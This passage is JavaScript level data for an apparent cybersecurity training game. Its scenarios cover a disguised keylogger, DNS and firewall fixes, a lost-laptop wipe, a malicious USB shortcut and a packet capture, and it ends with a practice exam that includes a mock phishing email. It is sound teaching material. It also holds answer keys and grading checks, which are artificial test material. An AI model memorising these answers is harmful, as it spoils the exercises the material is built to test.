    {label:'Best cleanup plan',choices:["Quarantine the file, remove the WinUpdate entry, run a full scan, then change Walt's passwords from a clean device",'Rename svch0st.exe to svchost.exe','Delete the desktop shortcut and reboot','Turn off antivirus so the pop-ups stop'],ok:'Good plan. It logged keystrokes (GetAsyncKeyState, keylog.dat), so his passwords must change.'}],
 chips:['cat notes.txt','startups --offline /mnt/walt-pc','ls /mnt/walt-pc/Users/walt/AppData/Roaming','find /mnt/walt-pc -name "*.exe"','file ','strings '],
 hints:['Read notes.txt, then run startups --offline /mnt/walt-pc to see what starts with Windows.','Look for the entry that is not signed. Its image path tells you where the file is.','The real svchost.exe lives in C:\\Windows\\System32. One spelled with a zero, in AppData, is a fake.','Run strings /mnt/walt-pc/Users/walt/AppData/Roaming/WinUpdate/svch0st.exe and look for a web address.'],
 learn:'Malware hides behind names that look like Windows files and restarts itself from a startup entry such as a Run key. Inspect a sick PC from a clean boot, check unsigned startup entries first, and use strings to find where it reports to. Tools like Sysinternals Autoruns do the startup check on real machines.'},

/* ---------- Network setup 3: DNS ---------- */
{id:'fnd-net3',track:'foundations',type:'net',v:3,code:'HP-0306',name:'DNS down at the school',site:'Halvern Primary School',client:'Tobias Grey, IT coordinator',tx:13,ty:92.5,cash:200,xp:50,rep:6,tools:['term'],user:'tech',host:'staff-laptop-12',
 brief:"Since Monday, staff laptops can't open the school portal or any website by name, but the network seems to be up. Tobias thinks it's DNS. You're on a staff laptop with a copy of the DHCP server's config.",
 scope:'Work order HP-0306. In scope: staff-laptop-12 and the exported DHCP config. Signed by Tobias Grey.',
 objective:"Find why names don't resolve, and where to fix it for every laptop.",
 root:D({etc:D({'resolv.conf':F('# Generated by NetworkManager (from DHCP)\nsearch halvernprimary.hb\nnameserver 10.30.0.53'),'hosts':F('127.0.0.1 localhost\n::1 localhost')}),
  home:D({tech:D({'network-notes.txt':F('Summer upgrade (Tobias):\n- New DNS server dns02 at 10.30.0.10, live since Aug 28.\n- Old dns01 at 10.30.0.53 was switched off on Dec 1.\n- Gateway 10.30.0.1. Portal: portal.halvernprimary.hb\n- TODO: check everything points at dns02.'),
   'dhcpd.conf':F('# dhcp01 export, Dec 8\nsubnet 10.30.0.0 netmask 255.255.0.0 {\n  range 10.30.20.10 10.30.20.250;\n  option routers 10.30.0.1;\n  option domain-name "halvernprimary.hb";\n  option domain-name-servers 10.30.0.53;\n  default-lease-time 86400;\n}')})})}),home:['home','tech'],
 cmds:{nslookup:a=>{const name=a[0];if(!name)return{out:'usage: nslookup <name> [server]',err:true};const srv=a[1]||'10.30.0.53',fq=hpName(name);
   if(srv!=='10.30.0.10')return{out:`;; communications error to ${srv}#53: timed out\n;; communications error to ${srv}#53: timed out\n;; no servers could be reached`,err:true};
   const ip=HP_NAMES[fq];return ip?{out:`Server:   10.30.0.10\nAddress:  10.30.0.10#53\n\nName:     ${fq}\nAddress:  ${ip}`}:{out:`Server:   10.30.0.10\nAddress:  10.30.0.10#53\n\n** server can't find ${fq}: NXDOMAIN`,err:true}},
  dig:a=>{const at=a.find(x=>x.startsWith('@')),name=a.find(x=>!x.startsWith('@')&&!x.startsWith('+'));if(!name)return{out:'usage: dig [@server] <name>',err:true};const srv=at?at.slice(1):'10.30.0.53',fq=hpName(name);
   if(srv!=='10.30.0.10')return{out:`;; communications error to ${srv}#53: timed out\n;; no servers could be reached`,err:true};
   const ip=HP_NAMES[fq];return{out:`;; ->>HEADER<<- opcode: QUERY, status: ${ip?'NOERROR':'NXDOMAIN'}\n;; QUESTION SECTION:\n;${fq}.\t\tIN\tA\n`+(ip?`\n;; ANSWER SECTION:\n${fq}.\t300\tIN\tA\t${ip}\n`:'')+`\n;; SERVER: 10.30.0.10#53(10.30.0.10)`}},
  ping:a=>{const t=a.filter(x=>!x.startsWith('-'))[0];if(!t)return{out:'usage: ping <host>',err:true};
   if(!/^\d+(\.\d+){3}$/.test(t))return{out:`ping: ${t}: Temporary failure in name resolution`,err:true};
   return hpUp(t)?{out:`PING ${t} 56(84) bytes of data.\n64 bytes from ${t}: icmp_seq=1 ttl=64 time=0.9 ms\n64 bytes from ${t}: icmp_seq=2 ttl=64 time=1.1 ms\n--- ${t} ping statistics ---\n2 packets transmitted, 2 received, 0% packet loss`}:{out:`PING ${t} 56(84) bytes of data.\n--- ${t} ping statistics ---\n4 packets transmitted, 0 received, 100% packet loss`,err:true}},
  ip:a=>a[0]&&a[0].startsWith('r')?{out:'default via 10.30.0.1 dev wlan0 proto dhcp metric 600\n10.30.0.0/16 dev wlan0 proto kernel scope link src 10.30.20.57'}:{out:'1: lo: <LOOPBACK,UP> mtu 65536\n    inet 127.0.0.1/8 scope host lo\n2: wlan0: <BROADCAST,MULTICAST,UP> mtu 1500\n    inet 10.30.20.57/16 brd 10.30.255.255 scope global dynamic wlan0'}},
 q:[{label:'DNS server the laptops are using',ph:'IP address',check:['10.30.0.53'],ok:'Right: resolv.conf, filled in by DHCP, still points at the old dns01.'},
    {label:'DNS server that works',ph:'IP address',check:['10.30.0.10'],ok:'Yes: dns02 answers.'},
    {label:'IP address of portal.halvernprimary.hb',ph:'IP address',check:['10.30.5.20'],ok:'Correct. The portal was up all along: only name lookups were broken.'},
    {label:'Where do you fix it for every laptop?',choices:['On the DHCP server: option domain-name-servers 10.30.0.10','In /etc/hosts on each laptop','Restart the portal server','Change the Wi-Fi password'],ok:'Right. Laptops learn their DNS server from DHCP, so fix it once there and new leases pick it up.'}],
 chips:['nslookup portal.halvernprimary.hb','cat /etc/resolv.conf','cat network-notes.txt','ping 10.30.5.20','nslookup portal.halvernprimary.hb 10.30.0.10','cat dhcpd.conf'],
 hints:['Run nslookup portal.halvernprimary.hb. Which server does it try?','cat /etc/resolv.conf shows the DNS server this laptop uses. Compare it with network-notes.txt.','Ask the new server directly: nslookup portal.halvernprimary.hb 10.30.0.10','Laptops get their DNS server from DHCP. Look at option domain-name-servers in dhcpd.conf.'],
 learn:'When the network works by IP but not by name, suspect DNS. resolv.conf shows which server a Linux host asks, nslookup and dig can query a chosen server, and DHCP hands the DNS setting to every device, so fix it there.'},

/* ---------- Help desk 4: lost laptop ---------- */
{id:'fnd-hd4',track:'foundations',type:'hd',v:4,code:'FD-0407',name:'Laptop lost on the ferry',site:'Fenwick & Day',client:'Ines Fenwick, partner',tx:55,ty:74.5,cash:220,xp:55,rep:6,tools:['term'],strict:1,user:'it',host:'fd-mdm',
 brief:'Owen Day left his work laptop on the 18:10 ferry last night and the ferry office has not found it. It holds client tax files. Ines wants it locked and wiped through the device management console, and the facts written down for the incident log.',
 scope:"Work order FD-0407. In scope: Owen's lost laptop, asset FD-LT-07, only. Every other device is out of scope. Signed by Ines Fenwick.",
 objective:'Find the device, check its encryption, lock it, wipe it and note when it was last seen.',
 fs:D({'email-from-ines.txt':F('Owen lost his laptop (asset FD-LT-07) on the 18:10 ferry yesterday.\nThe ferry office checked: not found.\nPlease lock it and wipe it. Do NOT touch his phone, he still has it.\n- Ines'),
  'mdm-help.txt':F('mdm list                  all enrolled devices\nmdm info <id>             details for one device\nmdm locate <id>           last known location\nmdm lock <id> "message"   lock it and show a message on screen\nmdm wipe <id>             erase the device (cannot be undone)')}),
 cmds:{mdm:a=>{const [sub,id,...rest]=a,st=SH.job.st;
   if(!sub||sub==='help')return{out:'mdm list · mdm info <id> · mdm locate <id> · mdm lock <id> "message" · mdm wipe <id>'};
   if(sub==='list')return{out:'ID     ASSET     USER     MODEL               OS          ENCRYPTION  LAST SEEN\n'+FD_DEV.map(d=>`${d.id}  ${d.asset.padEnd(9)} ${d.user.padEnd(8)} ${d.model.padEnd(19)} ${d.os.padEnd(11)} ${d.enc.padEnd(11)} ${d.seen}`).join('\n')};
   if(!['info','locate','lock','wipe'].includes(sub))return{out:`mdm: unknown command ${sub}. Try mdm help.`,err:true};
   const d=id&&fdFind(id);if(!d)return{out:`usage: mdm ${sub} <id>   (see mdm list)`,err:true};
   if(sub==='info')return{out:`device: ${d.id} · asset ${d.asset}\nuser: ${d.user}\nmodel: ${d.model} · ${d.os}\ndisk encryption: ${d.enc}${d.enc==='BitLocker'?' (XTS-AES 256), recovery key escrowed':''}\nlast check-in: ${d.seen}${st.lock&&d.id==='d-102'?'\npending: lock':''}${st.wipe&&d.id==='d-102'?', wipe':''}`};
   if(sub==='locate')return{out:`${d.id} last known location: ${d.loc} · ${d.seen}`};
   if(d.id!=='d-102')return fdOut(d,sub==='wipe'?' Wiping the wrong device destroys someone else\'s work.':'');
   if(sub==='lock'){st.lock=1;flag('lock');return{out:`Lock queued for d-102 (FD-LT-07). It locks the moment it reaches the internet and shows:\n"${rest.join(' ')||'This laptop belongs to Fenwick & Day. Please call 555-0100.'}"`,ok:1}}
   if(!st.lock){wrongTry();return{out:'Lock it first, with a return message, so anyone who finds it knows who to call while the wipe is pending.',err:true}}
   st.wipe=1;flag('wipe');return{out:'Remote wipe queued for d-102 (FD-LT-07). It runs at the next check-in and the device reports back when it is done.',ok:1}}},
 q:[{label:"Device ID of Owen's lost laptop",ph:'device id',check:a=>['d-102','fd-lt-07'].includes(a),ok:'Right: d-102 is asset FD-LT-07. Owen also has a phone and a retired laptop in the list.'},
    {label:'Can whoever finds it read the files?',choices:['No. BitLocker encrypts the disk, so it can not be read without the key','Yes, anyone can pull the disk and read it','Only if they guess Owen\'s email address','Encryption only protects the screen saver'],ok:'Right. Full-disk encryption is what keeps a lost laptop from leaking client files.'},
    {label:'Lock it with a return message',flag:'lock',how:'Terminal: mdm lock <id> "message"',done:'Lock queued'},
    {label:'Send the remote wipe',flag:'wipe',how:'Terminal: mdm wipe <id>',done:'Wipe queued'},
    {label:'Last check-in time for the incident log',ph:'time',check:a=>/18[:.\s]?22/.test(a),ok:'Logged: last seen Dec 8 at 18:22 at the Ferry Terminal.'}],
 chips:['cat email-from-ines.txt','cat mdm-help.txt','mdm list','mdm info ','mdm locate ','mdm lock ','mdm wipe '],
 hints:['Read the email from Ines, then run mdm list.','Owen has three devices. Match the asset tag FD-LT-07 to its device ID.','mdm info d-102 shows the encryption and the last check-in time.','Lock first: mdm lock d-102 "Please call Fenwick & Day 555-0100", then mdm wipe d-102.'],
 learn:"For a lost device: confirm exactly which device it is, check that it is encrypted, lock it with a return message, then wipe it, and log the facts. Full-disk encryption keeps the files out of a finder's hands."},

/* ---------- Network setup 4: firewall ---------- */
{id:'fnd-net4',track:'foundations',type:'net',v:4,code:'OC-0408',name:'Firewall rules at the clinic',site:'Old Town Clinic',client:'Nadia Rahman, practice manager',tx:61.5,ty:95.5,cash:220,xp:55,rep:6,tools:['cfg'],
 brief:"A vendor left the clinic's firewall wide open, and the patient records server can be reached from the internet over Remote Desktop. Patients still need the booking portal, and staff still need the records app and the web.",
 scope:'Work order OC-0408. In scope: the rule table of firewall OC-FW1. Signed by Nadia Rahman.',
 objective:'Fix the rule table so only the right traffic gets through.',
 tip:'Use the packet tester to see which rule matches, fix the table, then press Apply config.',
 cfg:{tab:'Firewall',title:'OC-FW1 · rule table',sub:'Checked top to bottom. The first match wins. No match means deny.',
  rules:{t:'Rules',foot:'Turn a rule off, or switch it between ALLOW and DENY. Then Apply.',rows:[
   {on:1,act:'ALLOW',src:'Any',dst:'Any',port:'Any',note:'TEMP vendor setup 2024'},
   {on:1,act:'ALLOW',src:'Internet',dst:'Booking portal',port:'443',note:'patients book online'},
   {on:1,act:'ALLOW',src:'Internet',dst:'Records server',port:'3389',note:'Dr. Ames from home'},
   {on:1,act:'ALLOW',src:'Staff LAN',dst:'Records server',port:'443',note:'records app'},
   {on:1,act:'ALLOW',src:'Staff LAN',dst:'Internet',port:'Any',note:'web and email'},
   {on:1,act:'DENY',src:'Any',dst:'Any',port:'Any',note:'default deny'}]},
  tester:{src:['Internet','Staff LAN','Guest Wi-Fi'],dst:['Records server','Booking portal','Internet'],port:['3389','443','22','80']}},
 q:[{label:'Internet can not reach the records server',flag:'fw_rec',how:'Test Internet to Records server on 3389 and 443.',test:c=>fwEval(c.rules,{src:'Internet',dst:'Records server',port:'3389'}).act==='DENY'&&fwEval(c.rules,{src:'Internet',dst:'Records server',port:'443'}).act==='DENY',done:'Blocked'},
    {label:'Internet reaches the booking portal on 443 only',flag:'fw_portal',how:'Test Internet to Booking portal on 443 and 22.',test:c=>fwEval(c.rules,{src:'Internet',dst:'Booking portal',port:'443'}).act==='ALLOW'&&fwEval(c.rules,{src:'Internet',dst:'Booking portal',port:'22'}).act==='DENY',done:'443 only'},
    {label:'Staff still reach the records app and the web',flag:'fw_staff',how:'Test Staff LAN to Records server and to Internet.',test:c=>fwEval(c.rules,{src:'Staff LAN',dst:'Records server',port:'443'}).act==='ALLOW'&&fwEval(c.rules,{src:'Staff LAN',dst:'Internet',port:'443'}).act==='ALLOW',done:'Working'},
    {label:'How should Dr. Ames reach the records from home?',choices:['Through the clinic VPN with MFA, then the records app','Remote Desktop straight from the internet, with a long password','Email the files to himself','A free remote-control app with its default password'],ok:'Right. Remote Desktop open to the internet is one of the most common ways ransomware gets in.'}],
 hints:['Use the packet tester: Internet to Records server on port 3389. Which rule matches first?','Rule 1 allows anything from anywhere, so the rules below it never get a say. Turn it off.','Rule 3 opens Remote Desktop (3389) to the internet. Turn it off or set it to DENY.','Keep rules 2, 4, 5 and 6 as they are. Test again, then Apply.'],
 learn:'Firewalls check rules top to bottom and the first match wins, so one allow-any rule at the top cancels everything below it. Never expose Remote Desktop to the internet: use a VPN with MFA. End the table with a default deny.'},

/* ---------- Help desk 5: found USB ---------- */
{id:'fnd-hd5',track:'foundations',type:'hd',v:5,code:'LL-0509',name:'USB stick in the library',site:'Lantern Library',client:'Ada Lindqvist, head librarian',tx:35,ty:59.5,cash:240,xp:60,rep:7,tools:['term'],user:'analyst',host:'sandbox',
 brief:"A cleaner found a USB stick labelled 'Payroll Q4' by the library's public PCs. Ada did the right thing and did not plug it in. You've attached it to an isolated sandbox with no network, mounted read-only at /media/usb.",
 scope:'Work order LL-0509. In scope: the found USB stick, examined in your isolated sandbox only. Signed by Ada Lindqvist.',
 objective:'Work out what the stick would do if someone opened it, without running anything.',
 root:D({home:D({analyst:D({'sandbox-rules.txt':F('Sandbox rules\n- No network. Nothing on the stick runs here.\n- The stick is mounted read-only at /media/usb.\n- Use ls -la, file and strings to look inside files safely.')})}),media:D({usb:LIB_USB})}),home:['home','analyst'],
 cmds:{mount:()=>({out:'/dev/sdb1 on /media/usb type vfat (ro,nosuid,nodev,noexec)'}),
  ping:()=>({out:'ping: connect: Network is unreachable (this sandbox has no network on purpose)',err:true})},
 q:[{label:'File a person is meant to click',ph:'file name',check:['payroll_q4_2026.xlsx.lnk'],no:'Look at the full name with ls -la. What is the very last extension?',ok:'Yes. Windows hides the .lnk ending, so it shows up as Payroll_Q4_2026.xlsx with a spreadsheet icon.'},
    {label:'What is it really?',choices:['A Windows shortcut that starts PowerShell','An Excel spreadsheet','A photo','A PDF'],ok:'Right: file shows a shortcut (.lnk) with command line arguments.'},
    {label:'Domain it would download from',ph:'domain',check:a=>domainIn(a,['quickshare.hb','files.quickshare.hb']),ok:'Correct. Add files.quickshare.hb to the blocklist and tell the other branches.'},
    {label:'Advice for library staff',choices:['Never plug a found USB stick into any PC. Bag it and hand it to IT for sandbox analysis','Plug it into the front desk PC to find the owner','Throw it in the bin','Put it in lost and found for anyone to collect'],ok:'Right. Dropped USB sticks are a classic attack: curiosity does the rest.'}],
 chips:['cat sandbox-rules.txt','cd /media/usb','ls -la','file ','strings ','mount'],
 hints:['cd /media/usb, then ls -la to see every file, hidden ones too.','The payroll file has two extensions. Run file on it to see what it really is.','strings Payroll_Q4_2026.xlsx.lnk shows the command it would run.','The download address is inside DownloadString(...). Take the domain from it.'],
 learn:'USB drops work because people are curious. Windows hides the .lnk ending, so a shortcut that launches PowerShell can pass for a spreadsheet. Never plug found media into a work PC: examine it read-only in an isolated sandbox with tools like file and strings.'},

/* ---------- Network setup 5: packet capture ---------- */
{id:'fnd-net5',track:'foundations',type:'net',v:5,code:'TP-0510',name:'The chatty printer',site:'Tidewater Print Co.',client:'Gus Brandt, manager',tx:13,ty:77.5,cash:240,xp:60,rep:7,tools:['logs'],
 brief:"Tidewater's office network crawls every afternoon. Gus captured two minutes of traffic from the main switch. Find the device that floods the network and what it is sending.",
 scope:'Work order TP-0510. In scope: the capture file tidewater-afternoon.pcap. Signed by Gus Brandt.',
 objective:'Find the noisy device, the protocol it floods and how to fix it.',
 tip:'Filter the capture, count by a column, and tap a row for details.',
 logs:{tab:'Capture',title:'tidewater-afternoon.pcap',sub:'120 s from the core switch mirror port',unit:'packets',ph:'filter: src==10.40.0.21 · dns · dport==53',
  cols:[{k:'no',l:'No.'},{k:'time',l:'Time'},{k:'src',l:'Source'},{k:'dst',l:'Destination'},{k:'proto',l:'Protocol'},{k:'len',l:'Length'},{k:'info',l:'Info'}],
  stat:['src','dst','proto'],rows:TP_ROWS},
 q:[{label:'IP address of the noisy device',ph:'IP address',check:['10.40.0.50'],ok:'Right: 10.40.0.50 is PRN-LOBBY, the lobby printer.'},
    {label:'Protocol it floods the network with',ph:'protocol',check:a=>['ssdp','ssdp/upnp','upnp','udp 1900','udp/1900','1900'].includes(a),ok:'Yes: SSDP (UPnP discovery) announcements, again and again.'},
    {label:'Multicast address it sends them to',ph:'IP address',check:['239.255.255.250'],ok:'Correct: 239.255.255.250 is the SSDP multicast group, so every device on the network hears it.'},
    {label:'Best fix',choices:['Turn off the discovery features the printer does not need (SSDP/UPnP) and update its firmware','Unplug the core switch every afternoon','Give the printer a public IP address','Block all printing after lunch'],ok:'Right. Unused discovery services are noise at best and attack surface at worst.'}],
 hints:['Set Count by to Source. Which address sent the most packets?','Tap that address in the counts to filter on it, then look at the Protocol column.','Its packets go to a multicast address on port 1900: that is SSDP.','Fix it by turning off the printer features nobody uses, like SSDP/UPnP discovery, and updating its firmware.'],
 learn:'Packet captures show who talks to whom. Counting by source finds a noisy device fast, and filters (src==, dport==, protocol names) narrow it down. Turn off services a device does not need: fewer features means less noise and less attack surface.'},

/* ---------- certification day ---------- */
{id:'fnd-cert',cert:1,track:'foundations',code:'HB-CERT-F',name:'Certification day: Foundations',site:'Testing Center',client:'Halvern Bay Testing Center',tx:40,ty:74.5,cash:1000,xp:200,rep:20,pass:75,tools:['exam','term','mail'],user:'candidate',host:'exam-ws-07',
 brief:'A practice day in the style of Security+ questions: ten scenario questions and two hands-on lab tasks. Your score is the share you get right on the first try, and the pass mark is 75%. Practice only: it is not linked to any real exam.',
 scope:'Practice exam HB-CERT-F. In scope: the exam workstation, its lab terminal and its practice inbox. Signed by the Testing Center proctor.',
 objective:'Score 75% or more on first tries.',
 tip:'Answer in the Exam tab. The two lab tasks use the Terminal and Mail tabs.',
 exam:{title:'Foundations practice exam',note:'Your score counts answers that are right on the first try. A wrong pick stays open, so you still learn the right answer.'},
 fs:D({'lab.txt':F('Lab task 1: count the failed logins that came from 203.0.113.77 in auth.log.\nLab task 2: one email in the practice inbox is phishing. Report it in the Mail tab.\nTools: grep, wc, sort, uniq, cut, awk.'),'auth.log':F(FND_AUTH)}),
 mail:{box:'candidate@hbtesting.hb',msgs:[
  {id:'x1',from:'Halvern Bay Testing Center <proctor@hbtesting.hb>',subj:'Your practice session starts at 09:00',date:'Wed 07:30',hdr:[['Authentication-Results','spf=pass smtp.mailfrom=hbtesting.hb; dkim=pass header.d=hbtesting.hb; dmarc=pass']],body:'Good morning,\n\nYour practice session starts at 09:00 at workstation 7. Bring photo ID.\n\nThe proctor team'},
  {id:'x2',phish:1,from:'HBS IT Desk <it-desk@halvernbaysecurity-support.hb>',subj:'Password expires today: keep your current password',date:'Wed 07:52',
   hdr:[['Return-Path','<it-desk@halvernbaysecurity-support.hb>'],['Received','from mail.halvernbaysecurity-support.hb (198.51.100.66)'],['Authentication-Results','spf=pass smtp.mailfrom=halvernbaysecurity-support.hb; dkim=pass header.d=halvernbaysecurity-support.hb; dmarc=pass']],
   body:'Your Halvern Bay Security password expires today.\n\nTo keep your current password, confirm it here before 12:00:\n\n[Keep my password](http://halvernbaysecurity-support.hb/keep)\n\nIT Desk'},
  {id:'x3',from:'Dee Okafor <dee@halvernbaysecurity.hb>',subj:'Good luck today',date:'Wed 08:01',hdr:[['Authentication-Results','spf=pass smtp.mailfrom=halvernbaysecurity.hb; dkim=pass header.d=halvernbaysecurity.hb; dmarc=pass']],body:'Take your time on each question and read every choice.\n\nDee'}]},
 q:[{exam:1,short:'Ransomware and the CIA triad',label:"Ransomware encrypts a clinic's files so staff can not open them. Which part of the CIA triad is hit first?",choices:['Availability','Confidentiality','Integrity','Non-repudiation'],ok:'Availability: the data still exists but nobody can use it. Many ransomware gangs also steal data, which hits confidentiality too.'},
    {exam:1,short:'True MFA',label:'Which login uses true multi-factor authentication?',choices:['A password plus a code from an authenticator app','A password plus a security question','Two different passwords','A PIN plus a password'],ok:'Something you know plus something you have. A security question is just another thing you know.'},
    {exam:1,short:'Least privilege',label:'A new receptionist needs the booking system. What does least privilege mean here?',choices:['Access to the booking system only, nothing more','Admin rights so they never get stuck',"Share the manager's account for the first week",'Access to everything, removed later'],ok:'Only the access the job needs, which limits the damage if the account is misused.'},
    {exam:1,short:'Replace Telnet',label:'A device offers remote login over Telnet. What should replace it?',choices:['SSH','FTP','HTTP','SNMPv1'],ok:'SSH encrypts the session. Telnet sends passwords in plain text.'},
    {exam:1,short:'Hashing',label:'What is a hash function used for in security?',choices:['Checking integrity: the same input always gives the same fixed-size digest','Encrypting files so they can be decrypted later','Compressing large files','Hiding a message inside a picture'],ok:'Hashes are one-way. They show a file or password has not changed. They are not encryption.'},
    {exam:1,short:'Symmetric encryption',label:'Which of these is a symmetric encryption algorithm?',choices:['AES','RSA','ECC','Diffie-Hellman'],ok:'AES uses the same key to encrypt and decrypt. RSA and ECC are asymmetric, and Diffie-Hellman is a key exchange.'},
    {exam:1,short:'3-2-1 backups',label:'What does the 3-2-1 backup rule say?',choices:['3 copies of the data, on 2 different media, with 1 copy offsite','3 backups a day, by 2 admins, with 1 password','Keep backups for 3 years, 2 months and 1 day','3 servers, 2 firewalls and 1 VPN'],ok:'Also test your restores, and keep one copy offline or immutable so ransomware can not reach it.'},
    {exam:1,short:'Incident response order',label:'Which order matches the incident response lifecycle?',choices:['Preparation, detection and analysis, containment, eradication and recovery, lessons learned','Containment, preparation, lessons learned, detection','Detection, lessons learned, preparation, eradication','Eradication, detection, preparation, containment'],ok:'Prepare first, then detect and analyze, contain, eradicate and recover, and finish with lessons learned.'},
    {exam:1,short:'Physical controls',label:'Which of these is a physical security control?',choices:['A badge reader on the server room door','A firewall rule','An acceptable use policy','Antivirus software'],ok:'Badge readers, locks and cameras are physical. Firewalls and antivirus are technical; policies are administrative.'},
    {exam:1,short:'Compensating control',label:'A legacy machine can not be patched but must stay in use. What is the best compensating control?',choices:['Put it on its own network segment with strict firewall rules','Turn off its logging to save space','Give everyone admin rights on it','Connect it straight to the internet for updates'],ok:'Segmentation limits who can reach it, which makes up for the missing patches.'},
    {short:'Lab: count failed logins',label:'Lab task 1: failed logins from 203.0.113.77 in auth.log',ph:'number',check:['8'],ok:'Right: grep 203.0.113.77 auth.log | grep -c Failed gives 8.'},
    {short:'Lab: report the phish',label:'Lab task 2: report the phishing email',flag:'report',how:'Mail tab: open it and press Report phish.',done:'Reported',ok:'Right. The lookalike domain passes SPF because the attacker owns it. A pass only proves who sent it, not that it is safe.'}],
 chips:['cat lab.txt','cat auth.log','grep ','wc -l'],
 hints:['Your score counts first tries, so read every choice before you pick.','Lab task 1: grep 203.0.113.77 auth.log | grep -c Failed','Lab task 2: compare each sender domain with halvernbaysecurity.hb. A lookalike domain can still pass SPF.'],
 learn:'Security+ style exams mix concepts (the CIA triad, MFA, least privilege, cryptography, backups, incident response, control types) with hands-on tasks. Practising them until they are automatic is what makes exam day calm.'}
]);
